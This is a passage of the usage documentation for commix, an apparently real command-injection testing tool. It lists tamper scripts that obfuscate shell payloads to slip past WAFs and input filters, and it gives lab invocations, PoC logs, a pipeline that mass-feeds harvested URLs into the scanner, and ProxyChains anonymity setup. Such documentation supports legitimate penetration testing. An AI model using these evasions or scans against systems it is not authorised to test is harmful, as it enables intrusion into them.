| `dollarstars` | POSIX shell, not eval | Adds dollar sign followed by an asterisk ($*) between the characters in a given payload. |
| `nested` | POSIX shell, not eval | Adds double quotes (") around a given payload. |
| `printfoctal` | POSIX shell, not eval | Rewrites the command names and paths in a given payload as a command substitution of `printf`'s own octal escapes (`$(printf '\143\141\164')`), needing nothing beyond a strict POSIX shell - unlike `ansiquote`/`ansiquoteoctal`, it works against `dash` too, not only `bash`/`ksh`/`zsh`. |
| `singlequotes` | POSIX shell, not eval | Adds single quotes (') between the characters in a given payload. |
| `unicodequote` | POSIX shell, not eval | Replaces single quotes (') with the fullwidth apostrophe (U+FF07, ＇) in a given payload, for a filter that strips a literal quote before a later Unicode normalization step folds it back into one. |
| `uninitializedvariable` | POSIX shell, not eval | Adds (randomly generated) uninitialized bash variables between the characters of each command in a given payload. |

#### Whitespace

Replace or remove the space character a signature expects between a command and its arguments.

| Script | Applies to | Description |
|---|---|---|
| `multiplespaces` | any | Adds multiple spaces around operating system commands in a given payload. |
| `space2htab` | any | Replaces space character (' ') with horizontal tab (%09) in a given payload. |
| `space2plus` | any | Replaces space character (' ') with plus (+) in a given payload. |
| `cmd2redir` | POSIX shell | Rewrites a user-supplied 'command path' as 'command<>path', folding the one space between them into a redirection operator instead, for a target that lets no whitespace through at all. |
| `space2brace` | brace expansion | Replaces the space character (' ') with a brace expansion ({a,b}) in a given payload. |
| `space2ifs` | POSIX shell, not `--interpreter` | Replaces space character (' ') with the internal field separator ($IFS) in a given payload. Refused with `--interpreter`, whose program it would rewrite too. |
| `space2ifsraw` | POSIX shell | Replaces space character (' ') with '$IFS$9' (no braces, no quotes) in a given payload, for a filter that blocks both at once. |
| `space2randomblank` | POSIX shell | Replaces every occurrence of the payload's own whitespace with one drawn independently from a small set of equivalents (a tab, `${IFS}`, `$IFS$9`), rather than the one substitute every other `space2*` script settles on for the whole payload. |
| `space2vtab` | **Windows** | Replaces space character (' ') with vertical tab (%0b) in a given payload. |

A substitute that is an expansion (`${IFS}`, `$IFS$9`) is a separator only once the shell has
expanded it and split what it expanded, which is not what a shell does everywhere a space can
stand. Beside a keyword (`if`, `then`, `fi` and the rest), which is settled off the word as it was
written; after a command's own assignments, whose words are not split; in front of a digit, which
`$IFS$9` is read together with as one longer and equally empty parameter; and inside a quoted
literal, where it is the string's own text rather than the gap between two words. commix writes a
tab in those places, or leaves the whitespace as it was, so the payload still parses as the one it
was built to be. The substitutes that are a character of their own - a tab, a `+`, a `%20` - need
none of this.

#### Obfuscation

Rewrite the command itself - its name, its path, the order its characters come in - so what a filter
reads no longer matches what it is looking for.

| Script | Applies to | Description |
|---|---|---|
| `cmd2loop` | POSIX shell, not eval | Wraps the payload's command in a single-iteration 'for' loop, so it is reached through a shell keyword instead of a separator. |
| `cmd2var` | POSIX shell | Splits the name of the user-supplied operating system command across unset shell variables. |
| `cmd2wildcard` | POSIX shell | Replaces the paths in the user-supplied operating system command with wildcards (/[b]in/[c]at). |
| `dashlesstest` | POSIX shell, not eval | Writes what a payload reads a result by without a "-" of its own, for a target that strips a bare "-" outright: `test`'s numeric comparisons (equality as string comparison, ordering through `expr`, whichever side holds the plain number), a word's length, a byte's ordinal, and the marker a boolean answer is printed by. Between them that is every "-" the results-, boolean-, time- and file-based techniques write. The out-of-band technique follows it as well: the curl and interpreter transports and the name lookup chain are written without one, and the clients that cannot be (wget, openssl) are left out of the sweep. Not among them are the tempfile-based technique's own reading and the hex encoding the out-of-band name lookups carry output in - each goes through options, which are spelled with the character being avoided - and a run reaching either is told so. |
| `noletters` | POSIX shell, not eval | Rewrites a bare command name in a given payload as a filename glob of the same length (echo -> /???/????), resolved by the shell against '/bin' rather than typed as a word. Only reaches a target whose '/bin' holds exactly one file of that length; an ambiguous match is left as the glob and fails outright. |
| `printf2echo` | POSIX shell, not eval | Prints with `echo` wherever a payload prints with `printf`, for a target that refuses `printf` by name, and reads a byte with `echo -n $char | od -An -tuC | xargs` instead of `printf '%d' "'$char"` where the pipe is the separator under test. `echo` reads backslashes as escapes on some shells and a leading `-n` as an option, so such outputs may come back changed. |
| `randomcase` | any | Replaces each character in a user-supplied OS command's name with a random case, read back by `awk` where the shell cares which case it was given. Only the name, on either target - a fold over the arguments would lower their own letters with it. |
| `rev` | POSIX shell | Reverses (characterwise) the user-supplied operating system commands in a given payload - read back by `awk` where the separator under test is a `;` or a newline, and by `rev` through a pipe where it is anything else. |
| `slash2env` | POSIX shell, not eval | Replaces slashes (/) with environment variable value '${PATH%%u*}'. |
| `caret` | **Windows** | Adds caret symbol (^) between the characters in a given payload. |

#### Timing

Swap what the delay-based techniques ask the shell to wait with.

| Script | Applies to | Description |
|---|---|---|
| `sleep2timeout` | time-related only | Replaces 'sleep' with 'timeout' command in a given payload. A delay of none is written as `true`, and every other delay ends with status 0, as `sleep` does, so a command chained after it still runs. |
| `sleep2ping` | POSIX shell, time-related only | Replaces 'sleep' with the wait between 'ping' packets in a given payload. |
| `sleep2usleep` | POSIX shell, time-related only | Replaces 'sleep' with 'usleep' command in a given payload. |

#### Other

| Script | Applies to | Description |
|---|---|---|
| `xforwardedfor` | any | Appends a fake HTTP header 'X-Forwarded-For' (and similar). |

"POSIX shell" names what the script's syntax needs - `$IFS`, backticks, `printf` and the like - and
is enforced by skipping the script on a Windows target; "not eval" means the script is skipped when
testing for code injection (i.e. with `--eval`); "time-related only" means it applies to the
time-based and tempfile-based techniques alone; "not time-related" is the other way round - what the
script leaves in the payload only prints on a page, so it is skipped for those same two techniques,
which read their answer from a delay rather than from what the response shows.

"brace expansion" and "ANSI-C quoting" are each narrower than "POSIX shell": the target's shell has
to expand `{a,b}` where a command is expected, or read `$'\x63'` back as the character it names.
`bash` and `ksh` do both; a strict POSIX shell such as `dash` does neither, and a script needing one
of them simply finds nothing rather than reporting a target wrongly.

"PHP code injection only" and "Python code injection only" are the constraints that run the other
way. Those scripts rewrite the language the target evaluates rather than the shell it reaches, so
each applies only with its own `--eval` language and is skipped everywhere else - including against
a target that answers as a command shell.

`cmd2loop` decides what it can wrap from the payload in front of it rather than from the run it is
part of. It leaves the heuristic checks alone, because those ask the same question over several
separators at once so that whichever one the target honours answers it, and a loop would leave a
single command where there were three alternatives; the cmd.exe shape of those checks is passed
over on the same terms, recognised by what the payload carries instead of by an operating system
that is still a guess. Everything else - a payload that chains its steps with the separator being
tested - is wrapped whole, so the results-based, time-based, file-based and out-of-band techniques are
all covered, and a payload ending in a comment keeps that comment last so it still swallows
whatever the target's own command line carries after the injection point.

Several scripts given together are applied in a fixed order, each one transforming what the last
produced, so their effects combine rather than replacing one another. Each is applied once per
payload, to that payload alone - nothing a script does to one carries over into the next.

### Show available tamper scripts
Switch: `--list-tampers`

This option displays a list of tamper scripts included with commix. These scripts help bypass filters, Web Application Firewalls (WAFs), or input validation mechanisms during testing, allowing users to select the most suitable tamper script for their target.

```bash  
python commix.py --list-tampers
```

**PoC:** the first few of the forty-seven, each with what it does to a payload:
```text
[info] Listing available tamper scripts.
* jsvmescape.py - Reaches the payload's own require() through the constructor chain, for a sink evaluating inside a Node 'vm' sandbox rather than a plain eval().
* nashornexec.py - Rewrites the grammar's require() calls into a Java-interop shim, and its arrow function into an ECMAScript-5 equivalent, for a sink evaluating JavaScript through Java's Nashorn engine rather than Node.
* phpconcat.py - Runs the command through a PHP function named in concatenated pieces ('she'.'ll_e'.'xec').
* phphexname.py - Runs the command through a PHP function named in hex ("\x73\x68\x65\x6c\x6c\x5f\x65\x78\x65\x63").
```

### Alert on successful injection detection
Option: `--alert=ALERT`

This option executes the specified host operating system command(s) immediately when an injection point is detected. It enables automated responses such as triggering alerts, running custom scripts, or integrating with external monitoring tools upon successful vulnerability discovery.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --alert="sh sample.sh"
```

**PoC (`sample.sh` a one-line local script that appends to a log file):** the command runs on the machine commix is running on, immediately once the point is confirmed - not on the target:
```text
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
[info] Executing alerting shell command(s) 'sh /tmp/commix_alert_test/sample.sh'.
```
and `sample.sh`'s own log line was appended for real:
```text
ALERT FIRED: injection point confirmed
```

### Disable file logging
Switch: `--no-logging`

This option disables logging output to files, displaying all results exclusively in the console. It is useful for ephemeral testing scenarios or when privacy concerns require avoiding the creation of persistent log files.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --no-logging
```

**PoC:** the closing `"Fetched data logged to text files under '...'"` line - printed at the end of every other run in this file - never appears with this switch on:
```text
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
[info] Re-run with the '--os-shell' switch to access a command shell.
```

### Safely remove all data directory content
Switch: `--purge`

This option safely removes all data stored by commix in its data directory, including cache files, session data, and logs. It helps reset the tool’s state between tests to ensure a clean scanning environment without residual information from previous runs.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --purge
```

### Remove what this run wrote to the target
Switch: `--cleanup`

This option removes a file `--file-write` wrote, or a registry value (or key) `--reg-add` wrote, right after confirming the write - not deferred to the end of the run, since the technique state a deferred removal would need to replay moves on as the run keeps testing other things. It is opt-in: without it, what you asked commix to write stays exactly where you put it.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--file-write="local.txt" --file-dest="/tmp/remote.txt" --cleanup
```

**PoC:** the file is written, confirmed, then removed - and independently checking the container afterwards shows it is actually gone, not just reported as gone:
```text
[info] Attempting to write the contents of file '/tmp/cleanup_test.txt' to the remote directory '/tmp/commix_cleanup_poc.txt'.
[info] The file has been successfully created in remote directory: '/tmp/commix_cleanup_poc.txt'.
[info] Cleaning up the file written to '/tmp/commix_cleanup_poc.txt'.
[info] The file '/tmp/commix_cleanup_poc.txt' has been removed from the target.
```

### Adjust options for unstable connections
Switch: `--unstable`

This switch doubles the delay, the retries and the timeout the run works with, which suits a target reached over a connection that drops or answers unevenly. The doubled delay is the one the time-related techniques wait for; a results-based or file-based answer, read rather than timed, is not held back by it, except before a `--url-reload` reload.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --unstable
```

**PoC (with `-v1`):** what the switch settled, and what it left alone because the run had already
been given it:
```text
[debug] Doubling what an unstable connection needs more of, except where it was given: '--time-sec=10', '--retries=6', '--timeout=60'.
```

### Skip heuristic WAF/IPS detection
Switch: `--skip-waf`

This option disables commix’s heuristic detection of Web Application Firewalls (WAF), or other security mechanisms. It is useful when such detection mechanisms introduce false positives, slow down the scan, or interfere with payload delivery. Disabling WAF/IPS detection can improve performance and reduce noise in known environments but may also prevent commix from adapting payloads to bypass security filters.

Before any of that, the request stops naming commix: on consent the `User-Agent` becomes a browser's, drawn from the same list `--random-agent` reads, and the `Accept` and `Accept-Language` that go with it are sent in place of the catch-all `*/*` a scanner sends. A filter that reads the `User-Agent` has settled what to do with the request before anything it carries is looked at, so no amount of rewriting the payload is an answer to one. A header you set yourself is left as it stands.

When protection *is* found, commix asks whether to try getting past it and, if allowed, turns on the evasion that suits the target: chunked transfer encoding when the request carries POST data, and a set of tamper scripts covering the whitespace, the command names, the character casing and the client address that the request appears to come from. The set is chosen for the identified operating system, and it is stored in the session, so a resumed scan replays whatever got through the first time. Providing `--tamper` yourself turns this off, since the choice of evasion is then yours.

Should everything still be blocked, the evasion is stepped up to a heavier set - one that breaks up the command names differently and moves to another whitespace character - and the techniques are tried again with it. What was detected and what was turned on is written to the JSON report, when one is requested with `--report-json`, so a finding reached through evasion is not left looking like one against an unprotected target.

A block does not have to arrive as a status code. A filter that answers in-band serves its own short page with a `200`, and the application below is never reached - which anything reading the code alone takes for an ordinary answer, leaving the run to go on sending payloads that were refused before the sink. Such a page is told apart by how little it resembles the one the same target answered an ordinary request with, and is reported as `It seems some kind of WAF/IPS is protecting the target, answering in-band.`

Where the blocked response carries a recognizable signature, the product itself is named rather than spoken of in general terms - `'Cloudflare' is protecting the target.` instead of `It seems some kind of WAF/IPS is protecting the target.` The same name is appended to the "blocked IP", "browser verification" and "CAPTCHA" warnings when one of those is what actually answered. Recognized today: `Cloudflare`, `Akamai`, `Imperva Incapsula`, `F5 BIG-IP ASM`, `Sucuri`, `ModSecurity`, `FortiWeb`, `Citrix Application Firewall`, `Barracuda WAF`, `Wallarm` and `AWS WAF`.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --skip-waf
```

**PoC:** the `"Checking whether some kind of WAF/IPS is protecting the target."` line - present on every other run in this file - is skipped entirely, and detection goes straight ahead:
```text
[info] Testing connection to the target URL.
[info] Setting GET parameter 'addr' for tests.
```


> [!NOTE]
> - Without it, the result of the protection check is kept in the session: a resumed run does not send the probe again, and an evasion already agreed to is applied without asking.

### Run in offline mode
Switch: `--offline`

This option runs commix in offline mode, disabling update checks and any internet connectivity requirements. It is especially useful in restricted or air-gapped environments where external network access is limited or unavailable, ensuring uninterrupted operation without relying on external resources.

```bash  
python commix.py --offline
```

### Use simple wizard interface for beginners
Switch: `--wizard`

This option starts a simple, guided interactive wizard tailored for beginner users. It walks you through essential configuration steps in a clear, step-by-step manner, making the scanning process easier to understand and use, especially for newcomers.

```bash  
python commix.py --wizard
```

### Disable colored console output
Switch: `--disable-coloring`

This option disables colored output in the console, producing plain text instead. It is useful when logging scan results to files, or when running commix in terminals that do not support color formatting, ensuring readability and compatibility.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --disable-coloring
```

**PoC:** every other run captured in this file carries ANSI colour codes in its log lines (`\x1b[94m`, `\x1b[32m`, and so on); with this switch the same lines come out as plain text:
```text
[09:14:52] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
[09:14:52] [info] Fetched data logged to text files under '.../.output/localhost_8081/logs.txt'.
```

---

## Advanced usage tips

### Parsing target addresses from piped input (`stdin`) 
Commix supports reading target URLs directly from standard input (`stdin`), allowing seamless integration with other tools in a command-line pipeline. This enables powerful automation workflows where targets are dynamically discovered and tested in real-time without manual intervention.

Instead of specifying the `--url` option manually, you can pipe a list of URLs into commix. This is particularly useful when combining commix with reconnaissance tools such as:

- [`waybackurls`](https://github.com/tomnomnom/waybackurls) (for extracting historical URLs from the Wayback Machine)
- [`gau`](https://github.com/lc/gau) (GetAllURLs - for fetching known URLs from public sources)
- or custom scripts that generate or filter URLs dynamically

Commix will parse each line of input as a potential target, applying its injection detection logic accordingly.

**Advantages:**  
- Automation-friendly: Ideal for CI/CD pipelines and bug bounty workflows.
- Scalable: Test large volumes of URLs with minimal manual effort.
- Filterable: Combine with `grep`, `jq`, or `awk` to include/exclude certain patterns before testing.

```bash
echo "www.target.com" | waybackurls | grep vuln.php | python commix.py --data="addr=1" --os-cmd="whoami" --batch
```

### What a run exits with

A run says how it ended in its exit status, so a script gating on commix needs nothing parsed to
know what happened.

| Code | |
|---|---|
| `0` | An injection point was found. |
| `1` | The run ended on an error - the target could not be reached, an option would not hold, something went wrong on the way. |
| `2` | The run tested everything it was asked to and found nothing. |

`1` and `2` are kept apart because a target that came back clean and a scan that never got to look
are not the same answer, and a pipeline that treats them alike reports the second as the first.
What went wrong in the `1` case is in `errors` in the
[JSON report](https://github.com/commixproject/commix/wiki/Usage#store-run-results-to-a-json-file).

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --batch
case $? in
  0) echo "vulnerable" ;;
  2) echo "clean" ;;
  *) echo "the scan did not run - see the report" ;;
esac
```

### Using `SOCKS` proxies

A single `SOCKS` proxy needs nothing but [`--proxy`](https://github.com/commixproject/commix/wiki/Usage#route-all-traffic-through-a-specified-proxy): `--proxy="socks5://127.0.0.1:1080"` puts it under every request the run makes. ProxyChains is for what that option cannot do - **chaining** several of them.

ProxyChains is a powerful tool that enables transparent routing of all TCP traffic through one or more `SOCKS` proxies, such as a remote VPS `SOCKS` tunnel. It supports multi-hop `SOCKS` proxy chaining (e.g., Tor → SSH Tunnel → VPS), providing enhanced anonymity and routing flexibility. That multi-hop chaining is what it adds over `--proxy` (which already talks `socks4`/`socks5` natively, one hop deep) - running commix under it needs **no internal configuration changes** on commix's side at all.

To configure ProxyChains, edit its configuration file - typically located at `/etc/proxychains.conf` for system-wide settings or `~/.proxychains/proxychains.conf` for per-user configurations. Then, add your `SOCKS` proxy entry at the end of the file:

```bash
# remote SOCKS proxy
# socks5 your.proxy.ip 1080
```

> [!IMPORTANT]
> To prevent DNS leaks - where DNS requests bypass the proxy and could reveal your real IP address - make sure to uncomment or add the `proxy_dns` directive in your ProxyChains configuration file. Enabling this setting ensures that all DNS queries are routed through the proxy chain, maintaining your anonymity and privacy.

```bash
proxychains python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"
```

### Bridging `SOCKS` with `HTTP` proxy for traffic inspection

Reading the traffic in Burp Suite and leaving the network over a `SOCKS` proxy are two separate steps, and commix only needs to know about the first. Point [`--proxy`](https://github.com/commixproject/commix/wiki/Usage#route-all-traffic-through-a-specified-proxy) at Burp, and give Burp the `SOCKS` proxy as its own upstream (*Settings → Network → Connections → SOCKS proxy*): every request is then readable on the way through and still leaves over `SOCKS`.

Where Burp is not in play and something else has to do the forwarding, a tool such as [redsocks](https://github.com/darkk/redsocks) can stand a local `HTTP` endpoint in front of the `SOCKS` proxy, and commix is pointed at that instead.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --proxy="http://127.0.0.1:8080"
```

> Either way commix is given one `HTTP` proxy to talk to, while what happens past it - inspection, a `SOCKS` hop, or both - is settled outside the run.

---

## Exploitation Guides
Dive deeper into commix’s features with practical, battle-tested strategies that boost your testing efficiency and fine-tune your precision in real-world scenarios.

* Dive into a rich collection of practical, real-world examples demonstrating how commix can be leveraged against popular vulnerable targets such as DVWA, Mutillidae, and various specialized testbeds. The **[usage examples](https://github.com/commixproject/commix/wiki/Usage-examples)** section offers step-by-step examples illustrating everything from simple injection points to complex exploitation scenarios.

* Master the art of evasion with advanced payload tricks, creative encoding methods, and innovative techniques designed to bypass common input sanitization routines and Web Application Firewalls (WAFs). The **[filters bypass examples](https://github.com/commixproject/commix/wiki/Filters-bypass-examples)** section, covers a range of evasion techniques - such as whitespace manipulation, character encoding, separator chaining, and other advanced methods - to help you effectively bypass defenses.

* Unlock the power of commix with comprehensive examples for gaining interactive access to your target systems. The **[getting shells](https://github.com/commixproject/commix/wiki/Getting-shells)** section offers step-by-step examples on delivering, triggering, and maintaining reliable shell access throughout your assessments.

---
